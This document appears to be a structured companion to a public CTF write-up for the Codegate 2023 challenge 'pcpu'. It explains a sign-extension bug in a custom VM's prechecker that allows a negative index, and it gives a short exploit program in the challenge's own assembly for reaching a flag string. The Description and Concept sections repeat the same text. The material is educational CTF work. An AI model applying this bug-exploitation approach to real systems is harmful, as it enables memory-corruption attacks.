# pcpu

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4A6F0DE9B86A62A3`
> Repository: pwning/public-writeup
> Original path: codegate2023/pcpu/README.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2023/pcpu/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Codegate 2023
**Difficulty:** 

## Description

opcode 2 runs in the following manner: It has a global array (size 4) of struct that it assigns from: { uint64_t is_free; uint8_t buf[0x10000]; } The struct is initialized to is_free = 1 and first 8 bytes in buf is written to (uint64_t)(rand() % 10). This is also done when free'd (or goes out of context as the register holding this value get overwritten). During opcode execution, the program looks for a free struct, reads first 8 bytes of buf and copies a random string from the string table into the buf. The string table also has a pointer to flag, but that's at index 10 and thus not accessible because of % 10 in normal execution.

## Concept

opcode 2 runs in the following manner: It has a global array (size 4) of struct that it assigns from: { uint64_t is_free; uint8_t buf[0x10000]; } The struct is initialized to is_free = 1 and first 8 bytes in buf is written to (uint64_t)(rand() % 10). This is also done when free'd (or goes out of context as the register holding this value get overwritten). During opcode execution, the program looks for a free struct, reads first 8 bytes of buf and copies a random string from the string table into the buf. The string table also has a pointer to flag, but that's at index 10 and thus not accessible because of % 10 in normal execution.

## Objective

Reproduce the documented solution for pcpu and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploit

## Tools

python, radare2

## Phases

### exploitation: Exploit

To exploit the challenge, we use the sign extend bug to create a negative index, and trick prechecker into thinking that we are indexing offset 0xf8 instead of -8ull. This allows to write mark an allocate struct as free (i.e., set bot buf[0..8] = 10 and is_free = 1). flag: <REDACTED_FLAG>

Documented artifact:
alloc r0, 0x200
set r0[0], 0xf8
set r0[1..7], 0xff

alloc r2, 0x200
mov r2, r0
mov r0, 0
mov r0, r2[r0]

mov r2[r0], 1
mov r3, r0

mov r2[r0], 10
alloc r1, 100

loop:
mov r0, {idx}
mov r0, r2[r0]
print_args # r0 has flag byte
jmp loop

## Source

- Repository: `pwning/public-writeup`
- Path: `codegate2023/pcpu/README.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2023/pcpu/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
